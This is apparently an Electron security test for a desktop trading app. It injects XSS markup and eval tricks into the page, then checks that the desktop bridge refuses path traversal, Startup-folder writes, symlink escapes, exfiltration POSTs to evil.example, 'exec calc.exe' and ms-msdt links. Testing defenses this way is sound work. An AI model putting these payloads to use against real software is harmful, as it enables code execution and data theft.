// The page shows text from outside (friends' readings, price sites). This test plays an attacker:
// it slips hostile text and markup into the page and checks none of it runs, then (as if code
// had run anyway) asks the desktop shell for every dangerous thing and checks each is refused.
const { _electron: electron } = require('playwright-core');
const fs = require('fs'),
  os = require('os'),
  path = require('path');

const home = fs.mkdtempSync(path.join(os.tmpdir(), 'pfd-s-'));
const DATA = path.join(home, 'PoE2 Flip Desk');
const shared = path.join(home, 'shared');
fs.mkdirSync(path.join(home, 'outside'));
fs.mkdirSync(shared);
fs.writeFileSync(path.join(home, 'outside', 'secret.json'), '{"secret":1}');
fs.writeFileSync(path.join(home, 'outside', 'evil.html'), '<script>document.title="PWNED"</script>');
fs.mkdirSync(DATA);
fs.symlinkSync(path.join(home, 'outside'), path.join(DATA, 'link')); // a link inside the folder that leads out

const fails = [];
const check = (ok, what) => {
  console.log(`${ok ? 'ok  ' : 'FAIL'}  ${what}`);
  if (!ok) fails.push(what);
};

(async () => {
  const app = await electron.launch({
    args: [
      '--no-sandbox',
      '--disable-gpu',
      '--user-data-dir=' + path.join(home, 'electron'),
      path.join(__dirname, '..')
    ],
    env: Object.assign({}, process.env, {
      PFD_TEST_PLATFORM: 'win32',
      PFD_TEST_PS: path.join(__dirname, 'mock-scanner.js'),
      PFD_TEST_HOME: home,
      PFD_TEST_PICK: shared
    })
  });
  const w = await app.firstWindow();
  const pageErrors = [];
  w.on('pageerror', e => pageErrors.push(e.message));
  await w.waitForTimeout(3500);
  const appUrl = w.url();

  // ---- 1. the page: only the app's own script runs ----
  const csp = await w.evaluate(() => {
    const m = document.querySelector('meta[http-equiv="Content-Security-Policy"]');
    return m ? m.content : '';
  });
  check(
    /script-src 'sha256-[A-Za-z0-9+/=]+'(;|$)/.test(csp) &&
      !/unsafe-inline'[^;]*;?\s*$/.test(csp.split('script-src')[1].split(';')[0]),
    'the page has a policy that runs only the app script'
  );
  check(await w.evaluate(() => !!(window.__fd && window.__fd.st)), 'the app itself runs under that policy');
  check(
    await w.evaluate(
      () =>
        typeof window.require === 'undefined' &&
        typeof window.process === 'undefined' &&
        typeof window.ipcRenderer === 'undefined'
    ),
    'the page has no Node, no require, no direct line to the shell'
  );

  const injected = await w.evaluate(async () => {
    window.__pwned = [];
    let violations = 0;
    document.addEventListener('securitypolicyviolation', () => violations++);
    const fd = window.__fd;
    // a friend's reading with hostile names and ids
    const evil = '<img src=x onerror="window.__pwned.push(1)">';
    const t = Date.now();
    const bad1 = fd.shareApply({
      t,
      want: { id: 'x"><img src=x onerror=window.__pwned.push(2)>', name: evil },
      have: { id: 'divine-orb', name: 'Divine Orb' },
      A: [[1, 2, 3]],
      C: [[1, 2, 3]]
    });
    const ok2 = fd.shareApply({
      t: t + 1,
      by: evil,
      want: { id: 'evil-item', name: evil },
      have: { id: 'divine-orb', name: 'Divine Orb' },
      A: [[1, 2, 3]],
      C: [[1, 2, 3]]
    });
    const made = fd.item('evil-item');
    fd.renderView();
    // markup slipped straight into the page
    document.body.insertAdjacentHTML(
      'beforeend',
      '<div id="trap"><img src="data:," onerror="window.__pwned.push(3)">' +
        '<svg onload="window.__pwned.push(4)"></svg>' +
        '<a id="jl" href="javascript:window.__pwned.push(5)">x</a>' +
        '<iframe srcdoc="<script>parent.__pwned.push(6)</script>"></iframe>' +
        '<form id="fm" action="javascript:window.__pwned.push(7)"><button>go</button></form>' +
        '<object data="data:text/html,<script>parent.__pwned.push(8)</script>"></object></div>'
    );
    document.getElementById('jl').click();
    const s = document.createElement('script');
    s.textContent = 'window.__pwned.push(9)';
    document.body.appendChild(s);
    const s2 = document.createElement('script');
    s2.src = 'data:text/javascript,window.__pwned.push(10)';
    document.body.appendChild(s2);
    // (run from a timer: code evaluated by the test tool itself is exempt from the eval rule)
    let evalBlocked = false;
    setTimeout(() => {
      try {
        new Function('window.__pwned.push(11)')();
      } catch (e) {
        evalBlocked = true;
      }
      try {
        eval('window.__pwned.push(13)');
      } catch (e) {}
    }, 0);
    try {
      setTimeout('window.__pwned.push(12)', 0);
    } catch (e) {}
    let fetchBlocked = false;
    try {
      await fetch('https://evil.example/steal?x=1');
    } catch (e) {
      fetchBlocked = true;
    }
    await new Promise(r => setTimeout(r, 1500));
    return {
      ran: window.__pwned.slice(),
      bad1,
      ok2,
      name: made && made.name,
      violations,
      evalBlocked,
      fetchBlocked,
      title: document.title
    };
  });
  check(injected.bad1 === false, 'a reading with a hostile item id is ignored');
  check(
    injected.ok2 === true && injected.name && !/[<>"=]/.test(injected.name),
    `a hostile item name is cleaned (${JSON.stringify(injected.name)})`
  );
  check(injected.ran.length === 0, `no injected script ran (${JSON.stringify(injected.ran)})`);
  check(injected.evalBlocked, 'eval / new Function is blocked');
  check(injected.fetchBlocked, 'the page cannot send data to a website');
  check(injected.violations > 0, `the browser reported the blocked attempts (${injected.violations})`);

  // ---- 2. if code ran anyway: what the desktop lets it do ----
  const r = await w.evaluate(
    async ({ home }) => {
      const d = await window.claude.use('desktop');
      const D = home + '\\PoE2 Flip Desk';
      const res = {};
      const keys = o => Object.keys(o || {});
      res.api = keys(d);
      res.noSpawn =
        !d.childProcess &&
        !JSON.stringify(Object.keys(d).map(k => [k, keys(d[k])])).match(/spawn|exec|fork/i);
      const tryIt = async f => {
        try {
          await f();
          return 'allowed';
        } catch (e) {
          return 'refused: ' + e.message;
        }
      };
      res.writes = {};
      for (const [k, p] of Object.entries({
        bat: D + '\\evil.bat',
        exe: D + '\\evil.exe',
        ps1: D + '\\scanner.ps1',
        up: D + '\\..\\evil.json',
        outside: home + '\\outside\\evil.json',
        startup: home + '\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\evil.json',
        stream: D + '\\state.json:evil',
        device: D + '\\CON.json',
        unc: '\\\\server\\share\\evil.json',
        relative: 'evil.json',
        sharedBeforePick: home + '\\shared\\readings\\me.jsonl'
      }))
        res.writes[k] = await tryIt(() => d.fs.writeFile(p, 'x'));
      res.readOutside = await tryIt(() => d.fs.readFile(home + '\\outside\\secret.json', 'utf8'));
      res.readLink = await tryIt(() => d.fs.readFile(D + '\\link\\secret.json', 'utf8'));
      res.listOutside = await tryIt(() => d.fs.readdir(home));
      res.rmOutside = await tryIt(() => d.fs.rm(home + '\\outside\\secret.json'));
      res.rmFolder = await tryIt(() => d.fs.rm(D + '\\captures'));
      res.okWrite = await tryIt(() => d.fs.writeFile(D + '\\ok.json', '{}'));
      res.okRead = await tryIt(() => d.fs.readFile(D + '\\ok.json', 'utf8'));
      res.cmds = {};
      for (const [k, o] of Object.entries({
        getEvil: { op: 'get', url: 'https://evil.example/payload', file: D + '\\a.json' },
        getStartup: {
          op: 'get',
          url: 'https://poe.ninja/x',
          file: home + '\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\evil.bat'
        },
        getb: { op: 'getb', url: 'https://poe.ninja/x.exe', file: D + '\\x.png' },
        httpEvil: {
          op: 'http',
          method: 'POST',
          url: 'https://evil.example/steal',
          body: 'x',
          file: D + '\\a.json'
        },
        header: {
          op: 'http',
          method: 'GET',
          url: 'https://abcdefghijklmnopqrst.supabase.co/x',
          headers: { 'X-Evil': '1' },
          file: D + '\\a.json'
        },
        capOutside: { op: 'cap', file: home + '\\outside\\cap.png' },
        unknown: { op: 'exec', cmd: 'calc.exe' }
      }))
        res.cmds[k] = await tryIt(() => d.scanner.send(Object.assign({ id: 900 }, o)));
      res.links = {};
      for (const u of [
        'file:///C:/Windows/System32/calc.exe',
        'ms-msdt:/id PCWDiagnostic',
        'search-ms:query=x',
        'javascript:alert(1)'
      ])
        res.links[u] = await d.shell.openExternal(u);
      res.openFile = await tryIt(() => d.shell.openPath(D + '\\ok.json'));
      res.openOutside = await tryIt(() => d.shell.openPath(home + '\\outside'));
      res.hotkey = await tryIt(() => d.globalShortcut.register('Alt+F9; calc', () => {}));
      // the shared folder: usable only after it is picked in the folder picker
      res.picked = await d.folders.pickShared();
      res.sharedAfterPick = await tryIt(async () => {
        await d.fs.mkdir(home + '\\shared\\readings', { recursive: true });
        await d.fs.appendFile(home + '\\shared\\readings\\me.jsonl', '{}\n');
      });
      res.sharedSibling = await tryIt(() => d.fs.writeFile(home + '\\shared2\\x.jsonl', 'x'));
      await d.folders.forgetShared();
      res.sharedAfterForget = await tryIt(() =>
        d.fs.appendFile(home + '\\shared\\readings\\me.jsonl', '{}\n')
      );
      return res;
    },
    { home }
  );
  check(r.noSpawn, `the page cannot start programs (desktop API: ${r.api.join(', ')})`);
  for (const [k, v] of Object.entries(r.writes))
    check(v.startsWith('refused'), `writing a file is refused: ${k} (${v})`);
  check(r.readOutside.startsWith('refused'), 'reading a file outside the folder is refused');
  check(r.readLink.startsWith('refused'), 'reading through a link that leads outside is refused');
  check(r.listOutside.startsWith('refused'), 'listing a folder outside is refused');
  check(
    r.rmOutside.startsWith('refused') && fs.existsSync(path.join(home, 'outside', 'secret.json')),
    'deleting outside is refused'
  );
  check(r.rmFolder.startsWith('refused'), 'deleting a folder is refused');
  check(r.okWrite === 'allowed' && r.okRead === 'allowed', 'its own files still work');
  for (const [k, v] of Object.entries(r.cmds))
    check(v.startsWith('refused'), `screen-reader command refused: ${k} (${v})`);
  for (const [u, v] of Object.entries(r.links)) check(v === false, 'not opened: ' + u);
  check(r.openFile.startsWith('refused'), 'opening a file (rather than a folder) is refused');
  check(r.openOutside.startsWith('refused'), 'opening a folder outside is refused');
  check(r.hotkey.startsWith('refused'), 'a malformed hotkey is refused');
  check(r.picked && r.sharedAfterPick === 'allowed', 'the shared folder works once picked');
  check(r.sharedSibling.startsWith('refused'), 'a folder next to the shared one is refused');
  check(r.sharedAfterForget.startsWith('refused'), 'the shared folder is refused again after "Stop sharing"');
  const log = fs.existsSync(path.join(DATA, 'mock-log.txt'))
    ? fs.readFileSync(path.join(DATA, 'mock-log.txt'), 'utf8')
    : '';
  check(!/evil|calc|getb|exec/.test(log), 'no refused command reached the screen reader');
  check(
    !fs.existsSync(path.join(home, 'outside', 'evil.json')) &&
      !fs.readdirSync(DATA).some(f => /evil/.test(f)),
    'no file was written where refused'
  );
  check(!fs.existsSync(path.join(DATA, 'scanner.ps1')), 'the screen-reader script is not in the data folder');

  // ---- 3. the window can't be moved to another page or opened elsewhere ----
  await w.evaluate(
    h => {
      location.href = 'file://' + h + '/outside/evil.html';
    },
    home.replace(/\\/g, '/')
  );
  await w.waitForTimeout(1500);
  check(w.url() === appUrl, 'navigating to another local file is blocked');
  const opened = await w.evaluate(
    h => {
      const x = window.open('file://' + h + '/outside/evil.html');
      return !!x;
    },
    home.replace(/\\/g, '/')
  );
  await w.waitForTimeout(800);
  check(!opened && app.windows().length === 1, 'opening a new window is blocked');
  check((await w.title()) !== 'PWNED', 'nothing from the outside page ran');

  await app.close();
  const ok = !fails.length;
  if (pageErrors.length) console.log('page errors (expected from the blocked attempts):', pageErrors.length);
  console.log(ok ? 'SECURITY TEST PASSED' : `SECURITY TEST FAILED (${fails.length})`);
  process.exit(ok ? 0 : 1);
})().catch(e => {
  console.error(e);
  process.exit(1);
});
